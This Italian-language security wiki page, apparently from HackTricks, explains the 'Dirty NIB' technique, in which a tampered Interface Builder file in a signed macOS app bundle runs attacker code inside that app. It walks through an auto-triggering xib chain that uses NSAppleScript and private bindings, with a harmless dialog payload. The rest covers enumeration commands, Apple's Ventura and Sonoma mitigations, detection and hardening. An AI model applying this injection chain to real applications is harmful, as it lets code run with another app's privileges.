# <span class="translation-source-anchor" id="macos-dirty-nib"></span>NIB compromessi su macOS

{{#include ../../../banners/hacktricks-training.md}}

NIB compromessi si riferisce all’abuso dei file Interface Builder (.xib/.nib) all’interno di un bundle di app macOS firmato per eseguire logica controllata dall’attaccante all’interno del processo bersaglio, ereditandone così i diritti e le autorizzazioni TCC. Questa tecnica è stata documentata inizialmente da xpn (MDSec) e in seguito generalizzata e notevolmente ampliata da Sector7, che ha anche illustrato le mitigazioni di Apple in macOS 13 Ventura e macOS 14 Sonoma.<sup>[[1]](#references)[[2]](#references)</sup> Per approfondimenti e analisi dettagliate, consulta i riferimenti alla fine.

> In breve
> • Prima di macOS 13 Ventura: sostituire il file MainMenu.nib di un bundle (o un altro nib caricato all’avvio) poteva consentire in modo affidabile l’iniezione di codice nel processo e spesso l’escalation dei privilegi.  
> • Da macOS 13 (Ventura), con ulteriori miglioramenti in macOS 14 (Sonoma): la verifica approfondita al primo avvio, la protezione dei bundle, i Launch Constraints e la nuova autorizzazione TCC «Gestione app» impediscono in larga misura alle app non correlate di manomettere i nib dopo l’avvio. Gli attacchi possono comunque essere fattibili in casi specifici (ad esempio, strumenti dello stesso sviluppatore che modificano le proprie app o terminali a cui l’utente ha concesso l’accesso a Gestione app/Accesso completo al disco).

## <span class="translation-source-anchor" id="what-are-nibxib-files"></span>Cosa sono i file NIB/XIB

I file nib (abbreviazione di NeXT Interface Builder) sono grafi di oggetti dell’interfaccia utente serializzati, usati dalle app AppKit. Le versioni moderne di Xcode memorizzano file XML .xib modificabili, che vengono compilati in .nib durante la compilazione. Un’app tipica carica l’interfaccia utente principale tramite `NSApplicationMain()`, che legge la chiave `NSMainNibFile` dal file Info.plist dell’app e istanzia il grafo di oggetti in fase di esecuzione.

Punti chiave che rendono possibile l’attacco:
- Il caricamento dei NIB istanzia classi Objective‑C arbitrarie senza richiedere che siano conformi a NSSecureCoding (il caricatore di nib di Apple ricorre a `init`/`initWithFrame:` quando `initWithCoder:` non è disponibile).
- È possibile abusare di Cocoa Bindings per chiamare metodi durante l’istanziazione dei nib, compresi chiamate concatenate che non richiedono alcuna interazione dell’utente.


## <span class="translation-source-anchor" id="dirty-nib-injection-process-attacker-view"></span>Procedura di iniezione di NIB compromessi (prospettiva dell’attaccante)

La procedura classica, precedente a Ventura:
1) Crea un file .xib malevolo
- Aggiungi un oggetto `NSAppleScript` (o altre classi «gadget» come `NSTask`).
- Aggiungi un `NSTextField` il cui titolo contenga il payload (ad esempio, uno script AppleScript o argomenti di comando).
- Aggiungi uno o più oggetti `NSMenuItem` collegati tramite binding per chiamare metodi sull’oggetto bersaglio.

2) Attivazione automatica senza clic dell’utente
- Usa i binding per impostare il target e il selettore di una voce di menu, quindi richiama il metodo privato `_corePerformAction` affinché l’azione venga eseguita automaticamente al caricamento del nib. In questo modo non è necessario che l’utente faccia clic su un pulsante.

Esempio minimo di una catena ad attivazione automatica all’interno di un file .xib (abbreviato per chiarezza):
```xml
<objects>
  <customObject id="A1" customClass="NSAppleScript"/>
  <textField id="A2" title="display dialog \"PWND\""/>
  <!-- Menu item that will call -initWithSource: on NSAppleScript with A2.title -->
  <menuItem id="C1">
    <connections>
      <binding name="target" destination="A1"/>
      <binding name="selector" keyPath="initWithSource:"/>
      <binding name="Argument" destination="A2" keyPath="title"/>
    </connections>
  </menuItem>
  <!-- Menu item that will call -executeAndReturnError: on NSAppleScript -->
  <menuItem id="C2">
    <connections>
      <binding name="target" destination="A1"/>
      <binding name="selector" keyPath="executeAndReturnError:"/>
    </connections>
  </menuItem>
  <!-- Triggers that auto‑press the above menu items at load time -->
  <menuItem id="T1"><connections><binding keyPath="_corePerformAction" destination="C1"/></connections></menuItem>
  <menuItem id="T2"><connections><binding keyPath="_corePerformAction" destination="C2"/></connections></menuItem>
</objects>
```
Questo consente di eseguire codice AppleScript arbitrario nel processo bersaglio al caricamento del nib.<sup>[[1]](#references)</sup> Le catene avanzate possono:
- Istanziare classi AppKit arbitrarie (ad es., `NSTask`) e chiamare metodi senza argomenti come `-launch`.
- Chiamare selettori arbitrari con argomenti oggetto tramite il trucco di binding descritto sopra.
- Caricare AppleScriptObjC.framework per creare un bridge verso Objective-C e chiamare persino API C selezionate.
- Sui sistemi meno recenti che includono ancora Python.framework, creare un bridge verso Python e poi usare `ctypes` per chiamare funzioni C arbitrarie (ricerca di Sector7).<sup>[[2]](#references)</sup>

3) Sostituire il nib dell’app
- Copiare target.app in una posizione scrivibile, sostituire ad esempio `Contents/Resources/MainMenu.nib` con il nib malevolo e avviare target.app. Prima di Ventura, dopo una valutazione iniziale una tantum da parte di Gatekeeper, gli avvii successivi eseguivano solo controlli superficiali della firma; pertanto, le risorse non eseguibili (come i file .nib) non venivano convalidate di nuovo.

Esempio di payload AppleScript per un test visibile:
```applescript
set theDialogText to "PWND"
display dialog theDialogText
```


## <span class="translation-source-anchor" id="modern-macos-protections-venturamontereysonomasequoia"></span>Protezioni moderne di macOS (Ventura/Monterey/Sonoma/Sequoia)

Apple ha introdotto diverse misure di mitigazione sistemiche che riducono drasticamente la praticabilità di Dirty NIB in macOS moderni:<sup>[[2]](#references)</sup>
- Verifica approfondita al primo avvio e protezione del bundle (macOS 13 Ventura)
  - Al primo avvio di qualsiasi app (in quarantena o meno), viene eseguito un controllo approfondito della firma che copre tutte le risorse del bundle. In seguito, il bundle viene protetto: solo le app dello stesso sviluppatore (o esplicitamente autorizzate dall’app) possono modificarne i contenuti. Le altre app devono disporre della nuova autorizzazione TCC «Gestione app» per scrivere nel bundle di un’altra app.
- Vincoli di avvio (macOS 13 Ventura)
  - Le app incluse nel sistema o in macOS non possono essere copiate altrove e avviate; questo rende impraticabile l’approccio «copiare in /tmp, applicare la patch, eseguire» per le app del sistema operativo.
- Miglioramenti in macOS 14 Sonoma
  - Apple ha rafforzato Gestione app e corretto vulnerabilità note (ad es., CVE‑2023‑40450) segnalate da Sector7. Python.framework era già stato rimosso (in macOS 12.3), interrompendo alcune catene di escalation dei privilegi.
- Modifiche a Gatekeeper e alla quarantena
  - Per una trattazione più ampia di Gatekeeper, della provenienza e delle modifiche alla valutazione che hanno influito su questa tecnica, consulta la pagina indicata di seguito.

> Implicazioni pratiche
> • Su Ventura e versioni successive, in genere non è possibile modificare il file .nib di un’app di terze parti, a meno che il processo non disponga dell’autorizzazione Gestione app o non sia firmato con lo stesso Team ID dell’app di destinazione (ad es., gli strumenti per sviluppatori).  
> • Concedere l’autorizzazione Gestione app o Accesso completo al disco a shell e terminali riapre di fatto questa superficie di attacco a tutto ciò che può eseguire codice nel contesto di quel terminale.


### <span class="translation-source-anchor" id="addressing-launch-constraints"></span>Come affrontare i vincoli di avvio

A partire da Ventura, i vincoli di avvio impediscono di eseguire molte app Apple da posizioni non predefinite. Se si faceva affidamento su flussi di lavoro precedenti a Ventura, come copiare un’app Apple in una directory temporanea, modificare `MainMenu.nib` e avviarla, aspettati che non funzioni su versioni >= 13.0.


## <span class="translation-source-anchor" id="enumerating-targets-and-nibs-useful-for-research--legacy-systems"></span>Individuare le destinazioni e i file nib (utile per la ricerca e i sistemi meno recenti)

- Individuare le app la cui UI è basata su nib:
```bash
find /Applications -maxdepth 2 -name Info.plist -exec sh -c \
  'for p; do if /usr/libexec/PlistBuddy -c "Print :NSMainNibFile" "$p" >/dev/null 2>&1; \
   then echo "[+] $(dirname "$p") uses NSMainNibFile=$( /usr/libexec/PlistBuddy -c "Print :NSMainNibFile" "$p" )"; fi; done' sh {} +
```
- Trovare le risorse nib candidate all’interno di un bundle:
```bash
find target.app -type f \( -name "*.nib" -o -name "*.xib" \) -print
```
- Verificare in profondità le firme del codice (l’operazione fallirà se hai manomesso le risorse senza firmarle di nuovo):
```bash
codesign --verify --deep --strict --verbose=4 target.app
```

> Nota: nelle versioni moderne di macOS, la protezione dei bundle e TCC impediranno anche di scrivere nel bundle di un’altra app senza la debita autorizzazione.


## <span class="translation-source-anchor" id="detection-and-dfir-tips"></span>Suggerimenti per il rilevamento e la risposta agli incidenti informatici (DFIR)

- Monitoraggio dell’integrità dei file nelle risorse dei bundle
  - Tieni sotto controllo le modifiche a mtime/ctime di `Contents/Resources/*.nib` e delle altre risorse non eseguibili nelle app installate.
- Log unificati e comportamento dei processi
  - Monitora l’esecuzione imprevista di AppleScript all’interno delle app GUI e i processi che caricano AppleScriptObjC o Python.framework. Esempio:
    ```bash
    log stream --info --predicate 'processImagePath CONTAINS[cd] ".app/Contents/MacOS/" AND (eventMessage CONTAINS[cd] "AppleScript" OR eventMessage CONTAINS[cd] "loadAppleScriptObjectiveCScripts")'
    ```
- Verifiche proattive
  - Esegui periodicamente `codesign --verify --deep` sulle app critiche per assicurarti che le risorse siano rimaste intatte.
- Contesto dei privilegi
  - Verifica chi o cosa dispone dell’autorizzazione TCC “Gestione app” o dell’accesso completo al disco (in particolare terminali e agenti di gestione). Revocare queste autorizzazioni alle shell generiche impedisce di riattivare facilmente manomissioni di tipo Dirty NIB.


## <span class="translation-source-anchor" id="defensive-hardening-developers-and-defenders"></span>Rafforzamento delle difese (sviluppatori e responsabili della sicurezza)

- Preferisci le interfacce utente create a livello di codice o limita ciò che viene istanziato dai nib. Evita di includere nei grafi nib classi potenti (ad es. `NSTask`) ed evita binding che richiamano indirettamente selettori su oggetti arbitrari.
- Adotta il runtime hardened con Library Validation (già standard nelle app moderne). Anche se da solo non impedisce l’iniezione nei nib, blocca il caricamento agevole di codice nativo e costringe gli aggressori a usare payload basati solo su script.
- Non richiedere né usare permessi estesi di Gestione app negli strumenti generici. Se MDM richiede Gestione app, separa tale contesto dalle shell controllate dagli utenti.
- Verifica regolarmente l’integrità del bundle della tua app e fai in modo che i meccanismi di aggiornamento ripristinino automaticamente le risorse del bundle.


## <span class="translation-source-anchor" id="related-reading-in-hacktricks"></span>Letture correlate su HackTricks

Scopri di più su Gatekeeper, sulla quarantena e sulle modifiche alla provenienza che influiscono su questa tecnica:

{{#ref}}
../macos-security-protections/macos-gatekeeper.md
{{#endref}}


## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [xpn – DirtyNIB (articolo originale con esempio di Pages)](https://blog.xpnsec.com/dirtynib/)
- [2] [Sector7 – Portare alla luce l’iniezione nei processi: sfruttare tutte le app macOS usando file nib (5 aprile 2024)](https://sector7.computest.nl/post/2024-04-bringing-process-injection-into-view-exploiting-all-macos-apps-using-nib-files/)

{{#include ../../../banners/hacktricks-training.md}}
